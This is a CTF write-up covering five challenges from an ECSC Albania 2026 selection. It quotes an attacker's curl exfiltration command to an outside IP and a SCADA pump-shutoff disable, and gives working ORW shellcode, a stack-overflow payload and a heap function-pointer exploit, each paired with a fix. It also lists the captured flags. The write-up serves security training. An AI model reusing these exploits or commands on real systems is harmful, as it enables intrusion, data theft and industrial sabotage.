<div align="center">

<img src="assets/banner.svg" alt="Tirana to Bochum: a night highway with five milestones, one for each challenge, animated" width="100%">

<br>

![Event](https://img.shields.io/badge/ECSC%20ALBANIA-2026-3df0ff?style=for-the-badge&labelColor=0d0b14)
![Solved](https://img.shields.io/badge/SOLVED-5%20CHALLENGES-ff3d9a?style=for-the-badge&labelColor=0d0b14)
![Score](https://img.shields.io/badge/POINTS-1550-ffb020?style=for-the-badge&labelColor=0d0b14)
![Forensics](https://img.shields.io/badge/FORENSICS-VPN%20%2B%20SHELL%20HISTORY-b6ff3d?style=for-the-badge&labelColor=0d0b14)
![Crypto](https://img.shields.io/badge/CRYPTO-POHLIG--HELLMAN%20%C2%B7%20SHAMIR-ff3d9a?style=for-the-badge&labelColor=0d0b14)
![Pwn](https://img.shields.io/badge/PWN-ORW%20SHELLCODE%20%C2%B7%20HEAP-ff5a5a?style=for-the-badge&labelColor=0d0b14)

**Five stops on the road from Tirana to Bochum: an attacker reconstructed from logs, a smooth curve that falls apart, a threshold scheme whose shares add up, a gadget left in firmware and a function pointer behind a note.**

</div>

---

## 🏁 Captured flags

| # | Challenge | Category | Points | Flag |
|:-:|---|---|---:|---|
| 1 | Zeche SCADA Breach | Forensics / ICS-SCADA | 300 | `ECSC_AL{2770e263fc564ad99cdbabd2817bd9e4}` |
| 2 | Carbon Cipher (RIMS-ECC) | Cryptography | 300 | `ECSC_AL{cc63295ce401416fbb2976dd5c3b81d0}` |
| 3 | Zechen Tresor | Cryptography | 200 | not in my notes (Shamir and RSA partial decryption) |
| 4 | Tide Monitor (Pegel Monitor) | Pwn / Reverse | 350 | `ECSC_AL{85dc7713d26b4fb3a47b73953ba9f006}` |
| 5 | Heap Schleuse | Pwn / Heap | 400 | `ECSC_AL{a30ad9d39dc84bc28840393e127460d4}` |
| | **Total** | | **1550** | |

**Event:** ECSC Albania 2026 Internal Selection (Operation Ruhr-of-Engagement). **Date:** 8 and 9 June 2026.

> [!NOTE]
> Challenge 3 has no flag in my notes (the old line repeated the Carbon Cipher flag and was marked "separate instance"), so I do not write one. The images of that challenge use a local test flag. The [notes and limits](#-notes-and-limits) say what was re-created and what I re-ran.

---

## 📑 Contents

1. [Zeche SCADA Breach (Forensics, 300)](#1--zeche-scada-breach-forensics--ics-scada-300-points)
2. [Carbon Cipher, RIMS-ECC (Crypto, 300)](#2--carbon-cipher-rims-ecc-cryptography-300-points)
3. [Zechen Tresor (Crypto, 200)](#3--zechen-tresor-cryptography-200-points)
4. [Tide Monitor (Pwn, 350)](#4--tide-monitor-pegel-monitor-pwn--reverse-350-points)
5. [Heap Schleuse (Pwn, 400)](#5--heap-schleuse-pwn--heap-400-points)
6. [How I checked it](#6--how-i-checked-it)
7. [Notes and limits](#-notes-and-limits)

---

## 1. 🕵️ Zeche SCADA Breach (Forensics / ICS-SCADA, 300 points)

**Flag:** `ECSC_AL{2770e263fc564ad99cdbabd2817bd9e4}`

**Description:** VPN logs and mine terminal history from Zeche Zollverein. Connect and answer 7 questions.

Two evidence files were provided: `vpn_access.log` and `mine_terminal_history.txt`.

<div align="center">
<img src="assets/attack-timeline.svg" alt="A timeline of the attacker session from the fingerprint mismatch at 03:14:22 to the session reset at 05:41:09" width="100%">
</div>

### VPN log

- The VPN gateway runs on `10.200.5.1:1194/udp`.
- The first legitimate authentication is at `2025-03-01 06:02:11`.
- The malicious session starts at `2025-03-18 03:14:22`. A certificate fingerprint mismatch warning shows the attacker connecting from `185.220.101.45`, the same IP that is later used as C2.
- The attacker used a spoofed certificate: `Kp9Xm3NqTr7Ys4Fw2Jv8McBdRgHn1Uo6Lb5Xi2Qe7Nt`.

```bash
grep -E 'bound|fingerprint|185.220' vpn_access.log | cut -c1-200; head -6 vpn_access.log | tail -2
```

![The log lines with the gateway, the mismatch and the first authentication](images/01_vpn_log.png)

The mismatch line says `expected <the real fingerprint of kschmidt>, got Kp9Xm3...`. The login then succeeds one second later (`AUTH OK`, assigned `10.8.0.77`), so the attacker presented a different certificate and was still let in. The session ends at `05:41:09` with a connection reset.

### Terminal history

- The first command after access is `whoami`.
- SCADA sabotage: `set pump.zz07.emergency_shutoff disabled`.
- Exfiltration URL: `http://185.220.101.45:8443/exfil/upload`.

```bash
grep 'kschmidt' mine_terminal_history.txt
```

![The attacker commands, from whoami to the removal of the archive](images/02_terminal_history.png)

The sequence reads as a small plan: `whoami` and `id` (who am I), `ls /opt/scada/conf` (look around), the pump command (make the plant unsafe), `tar czf /tmp/.c.tgz ...` (collect the configuration and logs), `curl -s -F file=@/tmp/.c.tgz http://185.220.101.45:8443/exfil/upload` (send them out) and `rm /tmp/.c.tgz` (remove the traces). The upload goes to the same address that logged in over the VPN.

### All the answers in one place

`answers.sh` runs the searches and prints the facts:

```bash
bash answers.sh vpn_access.log mine_terminal_history.txt
```

![The eight facts printed by answers.sh](images/03_forensics_answers.png)

| Line | Command inside the script | What it does |
|---|---|---|
| `[1]` gateway | `grep -m1 -o 'bound): \[AF_INET\][0-9.:]*' ... \| sed 's/.*\]//'` | takes the address after `[AF_INET]` in the "link local (bound)" line, then `/udp` is added |
| `[2]` first legit auth | `grep -m1 'AUTH OK' ... \| cut -c1-19` | the first successful login, cut to the 19 characters of the timestamp |
| `[3]` malicious session | `grep 'fingerprint mismatch' ... \| cut -c1-19` | the timestamp of the mismatch warning |
| `[4]` attacker IP | `grep -o '[0-9]*\.[0-9]*\.[0-9]*\.[0-9]*' \| head -1` | the first IPv4 address of that line |
| `[5]` spoofed certificate | `sed 's/.*got //; s/)//'` | everything after `got `, without the closing bracket |
| `[6]` first command | `grep '03:1[0-9]' ... \| head -1 \| sed 's/.*: //'` | the first terminal line from 03:10 to 03:19, then the text after `: ` |
| `[7]` sabotage | `grep 'pump.zz07' ... \| sed 's/.*: //'` | the pump command |
| `[8]` exfiltration | `grep -o 'http://[^ ]*exfil[^ ]*'` | the URL with `exfil` in it |

After the 7 questions were answered correctly, the server revealed the flag.

> [!TIP]
> `[6]` filters on the time (03:1x). On evidence with several users that overlap, filter on the account first (`grep kschmidt`), as the screenshot of the terminal history does.

---

## 2. 🔑 Carbon Cipher, RIMS-ECC (Cryptography, 300 points)

**Flag:** `ECSC_AL{cc63295ce401416fbb2976dd5c3b81d0}`

**Description:** custom elliptic curve (RIMS-ECC) with a smooth order. Recover the private key and decrypt the flag.

<div align="center">
<img src="assets/pohlig-hellman.svg" alt="The order split into prime power blocks, each solved on its own and joined by the CRT" width="100%">
</div>

### Vulnerability

The curve order is B-smooth:

```
n = 2^8 x 3^5 x 5^3 x 7^2 x 11 x 13 x 17 x 19 x 23 x 29 = 11,738,611,396,512,000
```

So the ECDLP is easy with Pohlig-Hellman: the discrete logarithm is solved in every prime power subgroup and the pieces are joined with the Chinese Remainder Theorem. I checked the product: `256 x 243 x 125 x 49 x 11 x 13 x 17 x 19 x 23 x 29` is exactly `11738611396512000`. The largest prime is 29, so every subgroup needs at most 29 steps, while plain baby-step giant-step on the whole group would need about 108 million (the square root of `n`).

### Solution

1. Connect to the server and receive the public key `Q = d*G` and the encrypted flag.
2. Pohlig-Hellman: solve the ECDLP in each prime power subgroup with baby-step giant-step.
3. CRT gives the private key `d = 6411794052007890`.
4. Check: `d*G == Q`.
5. Decrypt the flag with `SHA256(str(d))` as the XOR key.

```python
factors = [(2,8),(3,5),(5,3),(7,2),(11,1),(13,1),(17,1),(19,1),(23,1),(29,1)]
d = pohlig_hellman(Q, factors)  # 6411794052007890
```

`d` is smaller than `n` (53 bits against 54), as it has to be.

### How the algorithm works (`scripts/solve_ph.py`)

For every prime power `q^e` that divides `n`:

| Step | Code idea | Why |
|---|---|---|
| `h = n // q^e` | the cofactor | multiplying by it moves a point into the subgroup of order `q^e` |
| `g = h*G` and `y = h*Q` | the points in that subgroup | now `y = d*g`, and only `d mod q^e` matters |
| `gam = q^(e-1) * g` | a point of order `q` | a small table `j*gam` for `j < q` is enough |
| loop `k = 0 .. e-1` | `x += table[ q^(e-1-k) * (y - x*g) ] * q^k` | finds the digits of `d mod q^e` in base `q`, one at a time |
| after the loop | `d = d mod q^e` | one congruence per prime power |

Finally the congruences are merged with the CRT: `d = sum(r_i * M_i * (M_i^-1 mod m_i)) mod n` with `M_i = n / m_i`.

The image shows the same attack on a sample instance (see the notes for the difference):

```bash
python3 solve_ph.py instance.json
```

![Pohlig-Hellman on the sample curve: residues, the CRT, the check and the decrypted flag](images/04_pohlig_hellman.png)

| Prime power | Residue of `d` (sample curve) |
|---|---:|
| `2^2` = 4 | 1 |
| `3^5` = 243 | 242 |
| `5` | 2 |
| `7` | 2 |
| `17` | 11 |
| `29` | 11 |
| **CRT** | `d = 14751557`, and `d*G == Q` is `True` |

> [!IMPORTANT]
> **Fix:** use a curve with a prime (or almost prime) order, such as P-256 or Curve25519.

---

## 3. 🏦 Zechen Tresor (Cryptography, 200 points)

**Flag:** not in my notes (see the note at the top). The images use a local test flag.

**Description:** Shamir's Secret Sharing and RSA. Key shares are given to the shaft operators and the vault key must be recovered.

<div align="center">
<img src="assets/shamir-sum.svg" alt="The integer Lagrange coefficients for one to five operators, all adding up to one, and the five step attack" width="100%">
</div>

### Vulnerability

The integer Lagrange coefficients always sum to 1, for any number of operators:

```
sum(int_coeffs) = 1  (for any n_ops)
```

Why: the Lagrange coefficients at 0 are the weights that give `f(0)` from the values `f(x_i)`. For the constant polynomial `f = 1` this gives `1 = sum(coefficient_i * 1)`, so the coefficients add up to 1. The server's shares are `coefficient_i * f(x_i) mod phi`, so `sum(all_shares) = f(0) = d (mod phi)`, and this means:

```
pow(enc, server_share, n) * pow(enc, your_share, n) = pow(enc, d, n) = plaintext
```

### Solution

1. Set `n_ops = 1`. The server holds 1 share and we hold 1 share.
2. Ask the server for a partial decryption of `enc_flag`. It returns `pow(enc_flag, server_share, n)`.
3. Compute `flag = partial * pow(enc_flag, your_share, n) % n`.
4. Convert the number to bytes.

```bash
python3 tresor.py
```

![The coefficient sums for one to five operators, and the recovered test flag](images/05_tresor.png)

The coefficient rows in the image are the integers `[2, -1]`, `[3, -3, 1]`, `[4, -6, 4, -1]`, `[5, -10, 10, -5, 1]` and `[6, -15, 20, -15, 6, -1]` (every one sums to 1). They are the coefficients of the form `(k+1), -k(k+1)/2, ...`, with signs that alternate.

> [!IMPORTANT]
> **Fix:** never give a user a share together with an oracle for the other share. A threshold scheme needs at least one share that the other party does not control.

---

## 4. 🌊 Tide Monitor, Pegel Monitor (Pwn / Reverse, 350 points)

**Flag:** `ECSC_AL{85dc7713d26b4fb3a47b73953ba9f006}`

**Description:** legacy NASM firmware binary. Authenticate with the station and upload a sensor payload.

### Binary analysis

- ELF 64-bit, statically linked, not stripped.
- Station code: `PEGE`, from `cmp eax, 0x45474550`.
- Buffer: `sub rsp, 0x100` (256 bytes).
- Read size: `0x120` bytes, so a 32 byte overflow.
- Gadget: `jmp rsi` at `0x40018d` (`_calibration_stub`).
- After the `read` syscall, `rsi` still points to the start of the buffer.
- The stack is executable (RWE).

```bash
file tide_monitor | cut -c1-150; readelf -lW tide_monitor | grep GNU_STACK; nm tide_monitor | grep -E 'calibration|handle_upload'; objdump -d -M intel --no-show-raw-insn tide_monitor | grep -A12 '<handle_upload>:' | head -14; objdump -d -M intel --no-show-raw-insn tide_monitor | grep -A2 '<_calibration_stub>:'; objdump -d -M intel --no-show-raw-insn tide_monitor | grep -B1 -A1 '0x45474550'
```

| Part of the command | What it shows |
|---|---|
| `file` | `ELF 64-bit LSB executable, x86-64, statically linked, not stripped` |
| `readelf -lW ... \| grep GNU_STACK` | the flags column says `RWE`: the stack can execute code |
| `nm ... \| grep -E 'calibration\|handle_upload'` | `_calibration_stub` at `0x40018d` and `handle_upload` at `0x4000e9` |
| `objdump ... handle_upload` | `sub rsp,0x100` at the start, and `mov edx,0x120` before the second `syscall` (the read) |
| `objdump ... _calibration_stub` | the single instruction `jmp rsi` |
| `objdump ... 0x45474550` | `cmp eax,0x45474550`, the station code |

![file, GNU_STACK RWE, the symbols, the 0x100 buffer, the 0x120 read, jmp rsi and the cmp with 0x45474550](images/06_tide_recon.png)

`0x45474550` stored little-endian is the bytes `50 45 47 45`, which is the text `PEGE`. The read of `0x120` into a buffer of `0x100` writes 32 bytes too many, and the buffer sits right below the saved return address, so the first 8 of those bytes replace it.

<div align="center">
<img src="assets/tide-stack.svg" alt="The buffer and the return slot, the 0x108 byte payload and the jump through the gadget back to the shellcode" width="100%">
</div>

### Solution

After the authentication with `PEGE`, send an open, read, write (ORW) shellcode:

```
[open('/home/ctf/flag.txt') + read + write shellcode][NOP padding to 0x100][ret -> 0x40018d]
```

The shellcode uses `lea rdi, [rip+offset]` for the file path inside the shellcode, so no `call` or `push` is needed. The path `/home/ctf/flag.txt` was found by trying common locations. The function returns to `jmp rsi`, which jumps to the start of the buffer, and the shellcode prints the file.

```asm
bits 64
    lea rdi, [rel path]       ; RIP relative, no call/push needed
    xor esi, esi              ; flags = O_RDONLY
    xor edx, edx
    mov eax, 2                ; open
    syscall
    mov edi, eax              ; the file descriptor
    mov rsi, rsp
    sub rsi, 0x800            ; a scratch buffer below the stack
    mov edx, 0x100
    xor eax, eax              ; read
    syscall
    mov edx, eax              ; as many bytes as were read
    mov edi, 1                ; stdout
    mov eax, 1                ; write
    syscall
    mov eax, 60               ; exit
    xor edi, edi
    syscall
path: db "/home/ctf/flag.txt", 0
```

The shellcode is 81 bytes, so the payload is `81 shellcode bytes + 175 NOP bytes + 8 address bytes = 0x108` bytes, with the address `8d 01 40 00 00 00 00 00` at the end. The script is short:

```python
sc = open(sys.argv[2], 'rb').read(); assert len(sc) <= 0x100
payload = sc + b'\x90' * (0x100 - len(sc)) + struct.pack('<Q', 0x40018d)
r = subprocess.run([sys.argv[1]], input=b'PEGE' + payload, capture_output=True)
```

```bash
python3 exploit_tide.py ./tide_monitor shellcode.bin
```

![The banner, the authentication and the flag printed by the shellcode](images/07_tide_exploit.png)

> [!IMPORTANT]
> **Fix:** read at most the size of the buffer, use a non-executable stack, and remove debugging gadgets such as `_calibration_stub` from production firmware.

---

## 5. 🧱 Heap Schleuse (Pwn / Heap, 400 points)

**Flag:** `ECSC_AL{a30ad9d39dc84bc28840393e127460d4}`

**Description:** heap-based binary. Obtain elevated access to retrieve the flag.

### Binary analysis

- ELF 64-bit PIE, dynamically linked.
- PIE leak: option 6 (System Diagnostics) prints `Status Handler @ <addr>`, the address of `print_cage_status` (offset `+0x1395` from the base).
- Target: `supervisor_panel` at PIE `+0x1436`, which calls `system("/bin/sh")`.
- Cage struct: `+0x00` name (max 0x1f bytes), `+0x20` note (copied with `memcpy`), `+0x38` function pointer (`print_cage_status`).
- The note is read as `0x7f` bytes into a stack buffer, then `memcpy(cage+0x20, buf, strlen(buf))`.

```bash
file heap_schleuse | cut -c1-120; nm heap_schleuse | grep -E 'print_cage_status|supervisor_panel'; printf 'leak delta = 0x%x\n' $((0x131f - 0x12e9))
```

![PIE executable, the two symbols and the distance between them](images/08_heap_recon.png)

The image is the sample binary (see the notes), where `print_cage_status` is at `0x12e9` and `supervisor_panel` at `0x131f`, so the distance is `0x36`. In the real binary the distance is `0x1436 - 0x1395 = 0xa1`.

### Vulnerability

The note field has 0x18 bytes, but `memcpy` copies `strlen(input)` bytes. The function pointer is at `cage+0x38 = cage+0x20+0x18`, so 24 bytes of padding followed by the address of `supervisor_panel` overwrite it.

<div align="center">
<img src="assets/heap-cage.svg" alt="The cage structure before and after the overflow, the PIE leak and why six address bytes are enough" width="100%">
</div>

### Exploit

```python
# 1. leak the PIE base with option 6
leak = <Status Handler addr>
pie_base = leak - 0x1395
supervisor = pie_base + 0x1436

# 2. register a cage with the overflowing note
payload = b'A' * 0x18 + p64(supervisor)

# 3. view the cage: cage->fn_ptr(cage) calls supervisor_panel -> system("/bin/sh")
```

A shell is obtained, and `cat /flag.txt` gives the flag.

**Why does the payload work although `p64` has NUL bytes?** `memcpy` copies `strlen(buf)` bytes, and `strlen` stops at the first NUL. A user-space address such as `0x55c78674b31f` has two zero bytes on top, so 24 + 6 = 30 bytes are copied. That is enough, because the old pointer (`print_cage_status`, also `0x55c7....`) already has `00 00` on top, so the six copied bytes complete the new address. The sample `exploit_heap.py` sends exactly six address bytes for this reason.

```bash
python3 exploit_heap.py ./heap_schleuse
```

![The leak, the computed target, the supervisor panel and the flag](images/09_heap_exploit.png)

The two printed addresses differ by `0x36`: `0x55c78674b2e9` plus `0x36` is `0x55c78674b31f`.

> [!IMPORTANT]
> **Fix:** copy with a bounded length (`strncpy` or `memcpy` with the size of the field), and keep function pointers out of structures that hold user data.

---

## 6. ✔️ How I checked it

All Python and shell steps that can run on a normal machine were run again while writing this document. The two sample ELF binaries are Linux programs and I could not run them on my Windows machine, so for those I checked the binary structure directly instead (below).

| Check | Result |
|---|---|
| `build_forensics.py` rebuilt the two evidence files | identical to `samples/vpn_access.log` and `samples/mine_terminal_history.txt` (only the Windows line ending differs) |
| `answers.sh` on the samples | the eight lines of image 03, character for character |
| `gen_instance.py` rebuilt the ECC instance | identical to `samples/instance.json` |
| `solve_ph.py instance.json` | the residues `1, 242, 2, 2, 11, 11`, `d = 14751557`, `d*G == Q` is `True`, and the flag text of image 04 |
| `tresor.py` | the five coefficient rows with `sum = 1`, `sum of shares = d (mod phi): True`, the local test flag |
| `n = 2^8 x 3^5 x ... x 29` | equals `11738611396512000`, and `d = 6411794052007890` is below it |
| `scripts/verify_samples.py` (new, standard library only) | reads the ELF structures itself, see below |

`verify_samples.py` prints, for the Tide Monitor sample: type EXEC with no dynamic segment (so static), `GNU_STACK` flags `RWE`, `_calibration_stub = 0x40018d` with the bytes `ff e6` (that is `jmp rsi`), `sub rsp,0x100`, `mov edx,0x120` and `cmp eax,0x45474550` in the code, and the shellcode (81 bytes, ends with the path, the `lea` displacement `0x37` points to the start of the path). The payload comes out as `0x108` bytes with the address bytes `8d 01 40 00 00 00 00 00`.

For the Heap Schleuse sample it prints: type DYN (PIE), `print_cage_status = 0x12e9`, `supervisor_panel = 0x131f`, delta `0x36`, the leak `0x55c78674b2e9` plus the delta gives `0x55c78674b31f` (as in image 09), and a byte-by-byte model of the overflow where `strlen` stops after 30 bytes and the result is the full address.

---

## 📝 Notes and limits

The original evidence, binaries, servers and screenshots were not available when I made the images, so **the images are not captures from the competition**. Everything was re-created from my notes:

- **Zeche SCADA Breach:** `vpn_access.log` and `mine_terminal_history.txt` are sample files that I wrote with the facts from the notes (gateway, times, attacker IP, spoofed certificate, commands, exfiltration URL). The other lines are made-up filler. The 7 questions are not in my notes, so `answers.sh` shows 8 facts, not the exact questions.
- **Carbon Cipher:** the curve with the order from the notes is not available to me, and I could not build a curve with exactly that order. The image runs the same Pohlig-Hellman code on a smaller sample curve that I found (`find_smooth_curve.c`): `p = 16777259`, order `2^2 * 3^5 * 5 * 7 * 17 * 29`. So `n`, `d`, `Q` and the residues in the image are different from the real ones. The flag plaintext is the one from the notes, encrypted by my own code with `SHA256(str(d))`. The notes say `SHA256(str(d))` is the XOR key, and I repeat the 32 byte digest for a longer message, which is my assumption. The real curve parameters and the real `Q` are not in my notes, only `n` and `d`.
- **Zechen Tresor:** a local model of the protocol with a 1024 bit RSA key. The flag is a local test value.
- **Tide Monitor:** `tide_monitor` is a sample that I wrote in NASM with the same facts as the notes (static, not stripped, `PEGE`, 256 byte buffer, read of `0x120`, `jmp rsi` at `0x40018d`, executable stack). The flag file `/home/ctf/flag.txt` on my machine holds the flag from the notes, so the exploit run prints it.
- **Heap Schleuse:** `heap_schleuse` is a sample written in C with the same struct layout and bug. The addresses are different (`print_cage_status` at `+0x12e9` and `supervisor_panel` at `+0x131f`), so the exploit reads the distance between them from the symbol table. The file `/flag.txt` holds the flag from the notes. The shell comes from `system("/bin/sh")`, as in the notes.
- **What I could not re-run:** the two ELF samples (Linux only), so the exploit scripts `exploit_tide.py` and `exploit_heap.py` and the images 07 and 09 were not run again. `verify_samples.py` checks the structure that those runs depend on, but it does not execute the programs. The compile and assemble steps (`tide_monitor.asm`, `shellcode_orw.asm`, `heap_schleuse.c`, `find_smooth_curve.c`) need `nasm`, `gcc` and a Linux machine; the finished binaries are in `samples/`.
- The explanation of why six address bytes are enough, and the derivation of why the Lagrange coefficients sum to 1, are my own reading of the code and the maths, not text from the notes.
- The scripts that read their own folder do so with `__file__`; the ones that use `sys.path.insert` are meant to run from the `scripts` folder.
- `make_shots.py`, the script that draws the images, is not included, because it only renders pictures and holds paths of my machine.
- The Kali terminal look is a template. All images are included unchanged.

**Scripts:** `build_forensics.py`, `answers.sh`, `ecclib.py`, `find_smooth_curve.c`, `gen_instance.py`, `solve_ph.py`, `tresor.py`, `tide_monitor.asm`, `shellcode_orw.asm`, `exploit_tide.py`, `heap_schleuse.c`, `exploit_heap.py`, plus `verify_samples.py` and `assets/make_assets.py` (the graphics) added here.
**Samples:** `samples/` (the two sample binaries, the shellcode, the two evidence files and the ECC instance).

---

<div align="center">

<sub>exploitcartel ⚡ every stop on the road had one small thing left behind</sub>

</div>
